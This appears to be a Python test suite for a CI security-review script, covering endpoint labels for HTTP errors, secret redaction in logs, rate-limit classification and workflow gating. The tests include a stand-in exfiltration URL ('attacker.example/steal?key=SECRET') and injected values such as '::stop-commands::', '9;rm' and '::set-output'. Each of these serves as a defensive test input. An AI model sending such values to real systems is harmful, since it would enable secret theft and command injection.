"""Incident #2136: make the installed reviewer's HTTP failure attributable.

The failed #2291/#2293 runs end at `INDEPENDENT_SECURITY_REVIEW_HOLD: HTTP_404`
with `Reviewer: none`. Nothing recorded which route returned the 404, so GitHub
PR/file/check reads, Anthropic `messages` and Gemini `generateContent` were all
indistinguishable. This is a diagnostics-only change: it adds a fixed
allowlisted endpoint label to the runner log while retaining the original receipt reason. It does
NOT reclassify any status, does not promote a 404 to availability, and cannot
turn a HOLD into a PASS.

The tests below assert that absence of behaviour change directly: a provider
404 still raises a plain Hold (never the availability type), and no URL, query
string, token or response body reaches the emitted label.
"""
import importlib.util
import io
import json
import unittest
from pathlib import Path
from unittest.mock import patch
from urllib.error import HTTPError

ROOT = Path(__file__).resolve().parents[3]
SPEC = importlib.util.spec_from_file_location(
    "wow_simple_security_review",
    ROOT / ".github" / "scripts" / "wow_simple_security_review.py")
m = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(m)

GITHUB = "https://api.github.com/repos/" + m.REPO
ANTHROPIC = "https://api.anthropic.com/v1/messages"
GEMINI = ("https://generativelanguage.googleapis.com/v1beta/models/"
          "gemini-2.5-flash:generateContent")


def fail(url, status, body, *, data=None, headers=None):
    with patch.object(m.HTTP_CLIENT, "open", side_effect=HTTPError(
            url, status, "error", {}, io.BytesIO(json.dumps(body).encode()))):
        return m.request_json(url, data=data, headers=headers)


class HttpAttributionTests(unittest.TestCase):
    def setUp(self):
        # Attribution of provider HTTP failures is pinned here; the shared
        # quota meter (#2136 B1) has its own tests and only records here.
        meter = patch.object(m.PROVIDER_METER, "admit")
        meter.start()
        self.addCleanup(meter.stop)

    def test_every_review_route_has_a_fixed_allowlisted_label(self):
        cases = (
            (GITHUB + "/pulls/2291", False, "GITHUB_API:GET:PR_METADATA"),
            (GITHUB + "/pulls/2291/files?per_page=100&page=2", False,
             "GITHUB_API:GET:PR_FILES"),
            (GITHUB + "/pulls/2291/reviews?per_page=100", False,
             "GITHUB_API:GET:PR_REVIEWS"),
            (GITHUB + "/commits/" + "a" * 40 + "/check-runs?check_name=x", False,
             "GITHUB_API:GET:CHECK_RUNS_READ"),
            (GITHUB + "/commits/" + "a" * 40, False, "GITHUB_API:GET:COMMIT_METADATA"),
            (GITHUB + "/check-runs", True, "GITHUB_API:POST:CHECK_RUN_CREATE"),
            (GITHUB + "/git/ref/heads/main", False, "GITHUB_API:GET:MAIN_REF"),
            (GITHUB + "/issues/2296/comments?per_page=100", False,
             "GITHUB_API:GET:ISSUE_COMMENTS"),
            (ANTHROPIC, True, "ANTHROPIC_API:POST:MESSAGES"),
            (GEMINI, True, "GEMINI_API:POST:GENERATE_CONTENT"),
        )
        for url, has_body, expected in cases:
            with self.subTest(url=url):
                self.assertEqual(m.safe_label(url, has_body), expected)

    def test_label_never_carries_request_data(self):
        for url in (
            GITHUB + "/pulls/2291/files?per_page=100&secret=TOKEN",
            GEMINI + "?key=SECRET",
            "https://attacker.example/steal?key=SECRET",
        ):
            with self.subTest(url=url):
                label = m.safe_label(url, True)
                self.assertNotIn("SECRET", label)
                self.assertNotIn("?", label)
                self.assertNotIn("attacker.example", label)

    def test_github_404_names_the_failing_github_stage(self):
        for url, expected in (
            (GITHUB + "/pulls/2291", "GITHUB_API:GET:PR_METADATA"),
            (GITHUB + "/commits/" + "a" * 40 + "/check-runs?check_name=WOW",
             "GITHUB_API:GET:CHECK_RUNS_READ"),
            (GITHUB + "/check-runs", "GITHUB_API:POST:CHECK_RUN_CREATE"),
        ):
            with self.subTest(url=url):
                import contextlib
                stderr = io.StringIO()
                with contextlib.redirect_stderr(stderr):
                    with self.assertRaises(m.Hold) as error:
                        fail(url, 404, {"message": "Not Found"},
                             data={} if url.endswith("/check-runs") else None)
                self.assertEqual(str(error.exception), "GITHUB_HTTP_404")
                self.assertIn("REVIEW_HTTP_DIAGNOSTIC:HTTP_404:" + expected,
                              stderr.getvalue())
                self.assertNotIn("Not Found", stderr.getvalue())

    def test_provider_404_stays_a_plain_hold_and_is_attributable(self):
        for url, expected, typed in (
            (ANTHROPIC, "ANTHROPIC_API:POST:MESSAGES", "ANTHROPIC_HTTP_404"),
            (GEMINI, "GEMINI_API:POST:GENERATE_CONTENT", "GEMINI_HTTP_404"),
        ):
            with self.subTest(url=url):
                import contextlib
                stderr = io.StringIO()
                with contextlib.redirect_stderr(stderr):
                    with self.assertRaises(m.Hold) as error:
                        fail(url, 404, {"error": {"message": "SECRET provider body"}},
                             data={"model": "claude-sonnet-4-6"}, headers={"x-api-key": "k"})
                self.assertNotIsInstance(error.exception, m.ProviderUnavailable)
                self.assertEqual(str(error.exception), typed)
                self.assertIn("REVIEW_HTTP_DIAGNOSTIC:HTTP_404:" + expected,
                              stderr.getvalue())
                self.assertNotIn("SECRET", stderr.getvalue())

    def test_structured_gemini_legacy_model_404_is_typed_unavailable(self):
        payload = {"error": {"code": 404, "status": "NOT_FOUND",
                   "message": "models/gemini-2.5-flash is not found for API version v1beta, "
                              "or is not supported for generateContent"}}
        with self.assertRaises(m.ProviderUnavailable) as unavailable:
            fail(GEMINI, 404, payload, data={"contents": []})
        self.assertEqual(str(unavailable.exception), "PROVIDER_MODEL_UNAVAILABLE")

    def test_ambiguous_gemini_404_never_becomes_typed_fallback(self):
        message = ("models/gemini-2.5-flash is not found for API version v1beta, "
                   "or is not supported for generateContent")
        for body in ({"error": {"message": message}},
                     {"error": {"code": 404, "status": "INVALID_ARGUMENT", "message": message}},
                     {"error": {"code": 404, "status": "NOT_FOUND", "message": "arbitrary 404"}},
                     [], {"error": "malformed"}):
            with self.subTest(body=body):
                with self.assertRaises(m.Hold) as hold:
                    fail(GEMINI, 404, body, data={"contents": []})
                self.assertNotIsInstance(hold.exception, m.ProviderUnavailable)
                self.assertEqual(str(hold.exception), "GEMINI_HTTP_404")

    def test_safe_preflight_get_metadata_endpoint_label(self):
        metadata_url = ("https://generativelanguage.googleapis.com/v1beta/models/"
                        "gemini-3.5-flash")
        self.assertEqual(m.safe_label(metadata_url, False), "GEMINI_API:GET:MODEL_METADATA")
        self.assertNotIn("secret", m.safe_label(metadata_url + "?secret=hidden", False))
        with self.assertRaises(m.Hold):
            fail(metadata_url, 404, {"error": {"code": 404, "status": "NOT_FOUND",
                                              "message": "model not available"}})
        # A credential-safe metadata GET cannot become a semantic-review PASS.

    def test_diagnostic_line_is_printed_for_every_http_failure(self):
        import contextlib
        stderr = io.StringIO()
        with contextlib.redirect_stderr(stderr):
            with self.assertRaises(m.Hold):
                fail(ANTHROPIC, 404, {"error": {"message": "not found"}}, data={})
        self.assertIn(
            "REVIEW_HTTP_DIAGNOSTIC:HTTP_404:ANTHROPIC_API:POST:MESSAGES",
            stderr.getvalue())
        self.assertNotIn("not found", stderr.getvalue())

    def test_transport_and_json_failures_keep_their_original_cause(self):
        from urllib.error import URLError
        with patch.object(m.HTTP_CLIENT, "open", side_effect=URLError("boom")):
            with self.assertRaises(m.Hold) as error:
                m.request_json(GITHUB + "/pulls/2291")
        self.assertEqual(str(error.exception), "GITHUB_TRANSPORT")
        self.assertFalse(hasattr(error.exception, "endpoint"))
        with patch.object(m.HTTP_CLIENT, "open") as opened:
            handle = opened.return_value.__enter__.return_value
            handle.read.return_value = b"not json"
            with self.assertRaises(m.Hold) as bad:
                m.request_json(ANTHROPIC, data={})
        self.assertEqual(str(bad.exception), "RESPONSE_JSON_INVALID")

    def test_untrusted_endpoint_is_refused_before_any_request(self):
        with self.assertRaises(m.Hold) as error:
            m.request_json("https://attacker.example/steal?key=SECRET", data={})
        self.assertEqual(str(error.exception), "REVIEW_ENDPOINT_UNTRUSTED")

    def test_non_http_holds_keep_their_exact_reason(self):
        self.assertEqual(str(m.Hold("SEMANTIC_SCHEMA_INVALID")), "SEMANTIC_SCHEMA_INVALID")
        self.assertEqual(str(m.Hold("HTTP_404")), "HTTP_404")
        self.assertFalse(hasattr(m.Hold("HTTP_404"), "endpoint"))


if __name__ == "__main__":
    unittest.main()


class GithubRefusalClassTests(unittest.TestCase):
    def _err(self, code, body, headers):
        return HTTPError(GITHUB + "/pulls/1", code, "forbidden", headers, io.BytesIO(json.dumps(body).encode()))

    def test_rate_limits_and_scope_denials_are_distinguished_without_body_text(self):
        cases = (
            ({"message": "API rate limit exceeded for installation ID 42"},
             {"x-ratelimit-remaining": "0", "x-ratelimit-reset": "1764560000"},
             "GITHUB_403:PRIMARY_RATE_LIMIT:remaining=0:reset=1764560000"),
            ({"message": "You have exceeded a secondary rate limit."}, {"retry-after": "60"},
             "GITHUB_403:SECONDARY_RATE_LIMIT:remaining=unknown:reset=unknown"),
            ({"message": "Resource not accessible by integration"}, {"x-ratelimit-remaining": "812"},
             "GITHUB_403:TOKEN_SCOPE_DENIED:remaining=812:reset=unknown"),
            ({"message": "Forbidden"}, {}, "GITHUB_403:FORBIDDEN_OTHER:remaining=unknown:reset=unknown"),
        )
        for body, headers, expected in cases:
            with self.subTest(expected=expected):
                label = m.github_refusal_class(self._err(403, body, headers))
                self.assertEqual(label, expected)
                self.assertNotIn("installation ID 42", label)

    def test_github_403_still_holds_and_logs_the_class(self):
        import contextlib
        err = self._err(403, {"message": "API rate limit exceeded"}, {"x-ratelimit-remaining": "0"})
        stderr = io.StringIO()
        with patch.object(m.HTTP_CLIENT, "open", side_effect=err), contextlib.redirect_stderr(stderr):
            with self.assertRaises(m.Hold) as cm:
                m.request_json(GITHUB + "/pulls/1", token="t")
        self.assertEqual(str(cm.exception), "GITHUB_HTTP_403")
        self.assertIn("REVIEW_HTTP_DIAGNOSTIC_DETAIL:GITHUB_403:PRIMARY_RATE_LIMIT", stderr.getvalue())


class GeminiQuotaClassTests(unittest.TestCase):
    URL = "https://generativelanguage.googleapis.com/v1beta/models/gemini-3.5-flash:generateContent"

    def _err(self, body):
        return HTTPError(self.URL, 429, "too many", {}, io.BytesIO(json.dumps(body).encode()))

    @staticmethod
    def _body(quota_id, value="20", delay="36.5s"):
        return {"error": {"code": 429, "status": "RESOURCE_EXHAUSTED", "message": "secret-ish text",
                          "details": [{"@type": "type.googleapis.com/google.rpc.QuotaFailure",
                                       "violations": [{"quotaId": quota_id, "quotaValue": value}]},
                                      {"@type": "type.googleapis.com/google.rpc.RetryInfo", "retryDelay": delay}]}}

    def test_per_day_and_per_minute_are_distinguished(self):
        cases = (("GenerateRequestsPerDayPerProjectPerModel-FreeTier", "GEMINI_429:PER_DAY:limit=20:retry=36s"),
                 ("GenerateRequestsPerMinutePerProjectPerModel-FreeTier", "GEMINI_429:PER_MINUTE:limit=20:retry=36s"))
        for quota_id, expected in cases:
            with self.subTest(quota_id=quota_id):
                self.assertEqual(m.gemini_quota_class(self._err(self._body(quota_id))), expected)

    def test_unstructured_or_hostile_body_is_unknown_and_never_echoed(self):
        self.assertEqual(m.gemini_quota_class(self._err({"error": {"message": "x"}})),
                         "GEMINI_429:UNKNOWN:limit=unknown:retry=unknown")
        label = m.gemini_quota_class(self._err(self._body("PerDay\n::stop-commands::x", value="9;rm", delay="1s\n")))
        self.assertEqual(label, "GEMINI_429:PER_DAY:limit=unknown:retry=unknown")
        err = HTTPError(self.URL, 429, "x", {}, io.BytesIO(b"not json"))
        self.assertEqual(m.gemini_quota_class(err), "GEMINI_429:UNKNOWN:limit=unknown:retry=unknown")

    def test_gemini_429_still_unavailable_and_logs_the_class(self):
        import contextlib
        err = self._err(self._body("GenerateRequestsPerDayPerProjectPerModel-FreeTier"))
        stderr = io.StringIO()
        with patch.object(m.HTTP_CLIENT, "open", side_effect=err), contextlib.redirect_stderr(stderr):
            with self.assertRaises(m.ProviderUnavailable) as cm:
                m._request_json_unmetered(self.URL, data={"contents": []}, method="POST")
        self.assertEqual(str(cm.exception), "PROVIDER_HTTP_429")
        self.assertIn("REVIEW_HTTP_DIAGNOSTIC_DETAIL:GEMINI_429:PER_DAY:limit=20:retry=36s", stderr.getvalue())
        self.assertNotIn("secret-ish", stderr.getvalue())


class SemanticFindingsLogTests(unittest.TestCase):
    def _log(self, receipt):
        import contextlib
        stderr = io.StringIO()
        with contextlib.redirect_stderr(stderr):
            m.log_semantic_findings(receipt)
        return stderr.getvalue()

    def test_findings_are_one_escaped_line(self):
        finding = {"severity": "high", "category": "governance", "file": "docs/x.md",
                   "detail": "line1\n::set-output name=x::y\u2028", "evidence": "e"}
        out = self._log({"verdict": {"findings": [finding]}})
        self.assertEqual(out.count("\n"), 1)
        self.assertTrue(out.startswith("REVIEW_SEMANTIC_FINDINGS:"))
        self.assertNotIn("\u2028", out)
        self.assertEqual(json.loads(out.split(":", 1)[1])[0]["category"], "governance")

    def test_no_findings_logs_nothing(self):
        self.assertEqual(self._log({"verdict": {"findings": []}}), "")
        self.assertEqual(self._log({"decision": "HOLD"}), "")


class QaInferenceReadinessGateTests(unittest.TestCase):
    """#2136: no Gemini inference until exact-head regression evidence is ready."""

    def setUp(self):
        import yaml
        path = Path(__file__).resolve().parents[2] / "workflows" / "wow-v17-independent-qa-check.yml"
        self.steps = yaml.safe_load(path.read_text())["jobs"]["qa"]["steps"]
        self.by_id = {s.get("id"): s for s in self.steps if s.get("id")}

    def test_readiness_runs_before_any_inference_path_step(self):
        order = [s.get("id") for s in self.steps]
        for step_id in ("review_credential", "preflight", "capture", "review", "recheck",
                        "source_review", "source_review_artifact"):
            self.assertLess(order.index("readiness"), order.index(step_id))
            self.assertIn("steps.readiness.outputs.ready == 'true'", self.by_id[step_id]["if"])
        self.assertNotIn("steps.readiness.outputs.ready", self.by_id["readiness"]["if"])

    def test_readiness_fails_closed_and_defers_only_on_pending(self):
        run = self.by_id["readiness"]["run"]
        self.assertIn("ready) echo \"ready=true\"", run)
        self.assertIn("echo \"ready=false\"", run)
        self.assertIn("RELEASE_READINESS_DISPOSITION_INVALID\"; exit 1", run)

    def test_decide_defers_only_on_explicit_false(self):
        decide = self.by_id["decide"]
        self.assertEqual(decide["env"]["INFERENCE_READY"], "${{ steps.readiness.outputs.ready }}")
        run = decide["run"]
        gate = '[ "$REVIEW_ACTIVE" = "true" ] && [ "${INFERENCE_READY:-}" = "false" ]'
        self.assertIn(gate, run)
        self.assertLess(run.index(gate), run.index("SOURCE_REVIEW_ARTIFACT_ID_MISSING"))
        self.assertIn('echo "count=0"', run[run.index(gate):run.index("SOURCE_REVIEW_ARTIFACT_ID_MISSING")])


class ReviewerReadTokenWorkflowTests(unittest.TestCase):
    WF = ROOT / ".github" / "workflows" / "wow-v17-simple-security-review.yml"

    def test_reads_use_a_read_only_app_token_with_github_token_fallback(self):
        text = self.WF.read_text()
        step = text.split("id: qa_read", 1)[1].split("- name:", 1)[0]
        self.assertIn("continue-on-error: true", step)
        perms = [l.strip() for l in step.splitlines() if l.strip().startswith("permission-")]
        self.assertEqual(sorted(perms), ["permission-checks: read", "permission-contents: read",
                                         "permission-pull-requests: read"])
        self.assertIn("GH_READ_TOKEN: ${{ steps.qa_read.outputs.token || github.token }}", text)
        # Publishing still uses its own separately minted checks-write token.
        self.assertIn("QA_APP_TOKEN: ${{ steps.qa.outputs.token }}", text)

    def test_workflow_installs_pinned_pyyaml_before_local_validation(self):
        text = self.WF.read_text()
        install_name = "Install pinned reviewer quota ledger driver"
        validate_name = "Validate reviewer code locally"
        self.assertLess(text.index(install_name), text.index(validate_name))
        install = text.split(install_name, 1)[1].split(validate_name, 1)[0]
        self.assertIn("'PyYAML==6.0.3'", install)

